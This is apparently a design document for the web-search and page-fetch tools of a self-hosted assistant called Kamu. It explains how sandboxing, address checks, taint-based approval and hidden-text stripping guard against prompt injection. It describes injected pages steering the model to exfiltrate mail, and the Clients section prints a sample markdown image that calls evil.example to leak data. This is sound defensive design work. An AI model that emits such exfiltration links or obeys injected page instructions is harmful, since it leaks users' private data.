# Web access

Kamu can search the web and read pages, like the assistants in Claude or
ChatGPT. Mail and a web connection together are what make prompt injection
dangerous: a web page can tell the model to put your mail into a URL, and an
email can tell it to search for something that carries your data. The design
below keeps that from happening quietly.

## Pieces

```mermaid
flowchart LR
  gw[Gateway - user agent<br/>no internet] -- MCP over a Unix socket --> web[kamu-web - user web]
  web -- HTTPS, public addresses only --> net((Internet))
  web -- DNS --> res[local resolver]
  gw -- MCP, loopback --> mail[Mail MCP server]
```

* **kamu-web** is a small MCP server with two tools:
  * `web.search`: an official search API gives back titles, links and
    snippets. **Tavily** (the default) works with no account in its keyless
    mode, which is rate-limited per IP address. A free Tavily key raises the
    limits. **Brave Search** needs a key. **SearXNG** is a search engine you
    run on this machine: no account, but see [below](#your-own-search-engine-searxng).
    Only the query and a result count are sent. Kamu asks for raw results only, never an AI-written answer.
    Results are cached in memory for 20 minutes, so repeated questions don't
    spend the quota.
  * `web.fetch`: reads one page and returns its readable text. Nothing on the
    page runs, images are not loaded, and hidden text is removed (see below).
* kamu-web runs as **its own system user** (`web`). That user has no home and
  cannot read kamu's config, state, sockets or mail. It is the only part of
  Kamu that can reach the internet. A search API key, if you use one, is a
  systemd credential that only this unit gets.
* The gateway talks to it over a **Unix socket** (`/run/kamu-web/web.sock`,
  mode 0660, group = the gateway user). No TCP port is opened, so nothing else
  on the machine can use the web tools.
* **The network is locked down three times:**
  1. **systemd:** `IPAddressDeny=` covers localhost, link-local, multicast,
     private ranges, CGNAT/Tailscale (100.64/10) and ULA (fc00::/7);
     `IPAddressAllow=` lets through only the DNS resolver. `SocketBindDeny=any`
     stops the unit from opening ports of its own.
  2. **nftables:** for the `web` user, DNS to the resolver only; everything
     local, private, link-local or multicast is rejected; only TCP 80/443 is
     allowed out.
  3. **kamu-web itself:** before every connection it resolves the host, refuses
     it if any address is not public, then connects to an address it checked.
     That covers redirects, so a page can't bounce a fetch to
     `http://127.0.0.1:8000`, and DNS rebinding.

## Your own search engine (SearXNG)

[SearXNG](https://docs.searxng.org) passes a search to several public search
engines and merges the results. No account or key, and nobody sees all your
searches under one name; the engines do see this machine's IP address, and
they sometimes refuse automated searches (a CAPTCHA) for a while.

```toml
[web]
search_provider = "searxng"
searxng_address = "127.0.0.80:8888"
```

* **Give it an address of its own** in 127.0.0.0/8, not 127.0.0.1. systemd can
  let the web unit through to an address but not to a port, and 127.0.0.1 is
  where everything else on the machine listens. kamu refuses 127.0.0.1 here.
* The exception is as narrow as it can be: systemd allows that one address,
  nftables that address and port, and kamu-web uses it for searches only.
  `web.fetch` still refuses every address on this machine, SearXNG's too. A
  service listening on `0.0.0.0` with the same port number would also answer
  there, so pick a free port.
* SearXNG must allow the `json` format (`search.formats`). Its rate limiter can
  stay off, since only this machine reaches it.
* Add a firewall guard so that only the web user (and you) can use its port:

```toml
[[firewall.guards]]
port = 8888
users = ["web", "@operator"]
label = "SearXNG"
```

## Rules in the gateway

The gateway makes the decisions, not the model (see [policy.md](policy.md)).
In the policy, tools carry labels:

```toml
[tools."mail.recent_messages"]
tier = "read"
private = true          # returns your personal data

[tools."web.search"]
tier = "read"
egress = true           # sends its arguments off this machine

[tools."web.fetch"]
tier = "read"
egress = true
url_argument = "url"    # the argument holding a URL
```

* **Private conversations ask first.** Once a `private` tool's output has
  entered a conversation, every `egress` call in that conversation needs your
  approval. This label is sticky, like taint. The approval shows the exact
  query or URL that would leave the machine, so you can see whether any of
  your mail is in it.
* **URL provenance.** `web.fetch` runs without asking only for a URL that you
  typed, or that an earlier search result or fetched page contained, matched
  exactly after normalization. A URL the model made up (for example one with
  data stuck on the end) needs approval. An attacker's page can only list
  fixed links. It can't know what is in your conversation, so it can't build
  a link that carries it.
* **Web output is untrusted.** Results are wrapped in `<untrusted_web.*>`
  tags and taint the conversation, so drafts and approvals after that are
  labelled.
* **Everything that leaves is recorded.** The audit log stores the arguments
  of every egress call (the query or URL) and the host it went to, even
  without `gateway.log_content`.
* **Approvals can continue the reply.** With `gateway.approval_wait` set, the
  reply waits for your decision (in kamu-chat or on the phone) and then goes
  on with the result. If you don't answer in time, the reply ends, and a later
  approval adds the result to the conversation.

## What a fetched page is reduced to

Scripts, styles, frames, forms, SVG, comments, navigation and footers are
dropped. So is anything a person reading the page would not see: elements
with `hidden` or `aria-hidden="true"`, `display:none`, `visibility:hidden`,
zero opacity or size, text moved off-screen, and screen-reader-only classes.
Hidden text is a common place for instructions aimed at an AI.

Links are kept as a list at the end, so the model can follow them (and they
become known URLs). Only text-like content types are read; at most
`web.fetch_max_bytes` are downloaded and `web.fetch_max_chars` passed on.

## Clients

A client must never load images or open links in a reply automatically. That
is a classic way to leak data: the model writes `![](https://evil.example/?q=…)`
and the client fetches it. `kamu-chat` prints text only. The companion app has
to do the same.

## Time and location

Two built-in tools need no network:

* `kamu.current_time` gives the current date and time in your time zone, or in
  any other IANA zone.
* `kamu.location` gives the location you set in `[locale]`. Keep it coarse (a
  city), since the model may use it in searches ("weather in …"). It is not
  marked private.

With `locale.date_in_prompt` (the default), the system prompt also gets a line
with today's date and your location. It changes once a day, so the model
server's prompt cache stays useful.

## Setting it up

1. Create the `web` system user (no home, no shell).
2. Optional: get a search API key (a free Tavily key, or a Brave key), store it
   as an encrypted credential (`systemd-creds encrypt --name=search-api-key …`)
   and set `web.search_credential = "search-api-key"`.
3. In `kamu.toml`, set `[web] enabled = true` (and `search_provider` if not
   Tavily); optionally set `[locale]` and `gateway.approval_wait`.
4. In the policy, add `web.search` and `web.fetch` with `egress = true` (and
   `url_argument = "url"` on fetch), and mark your mail tools `private = true`.
   `kamu-ctl config check` warns if a web tool isn't marked egress or no tool
   is marked private.
5. Apply the config. kamu renders `kamu-web.socket`, `kamu-web.service` and
   the firewall rules.

## Choices and what was left out

Hermes Agent's web tools were the reference. Two of its ideas were kept: a
choice of providers with a keyless one, and a short search cache. Three were
left out:

* **Scraping a search engine's pages** (DuckDuckGo, through the `ddgs`
  package). DuckDuckGo shows a bot challenge to clients that say what they
  are, and blocked browser-like requests after a handful of queries. `ddgs`
  also brings its own HTTP client, which would bypass kamu-web's address
  checks.
* **Rotating through several vendors' free tiers.** Every vendor would see
  your queries.
* **Extract through the search provider, multi-URL extract, and a page cache on
  disk.** kamu-web reads pages itself, so the provider never sees which pages
  you read. One URL per call keeps one approval per address.

## Limits

* Keyless search is rate-limited per IP address. On a shared or busy address
  it can be unavailable for minutes at a time; a free key fixes that.
* The search provider sees your queries, and every site you fetch sees the
  machine's IP address. That's how web search works. The approval rule makes
  sure nothing from your mail goes out without you seeing it.
* A query that doesn't come from mail can still hold personal things you typed
  yourself. Kamu treats your own messages as yours to send.
* A page can still lie or try to steer the model with visible text. The
  model's answer is only as good as its sources, so it lists them.
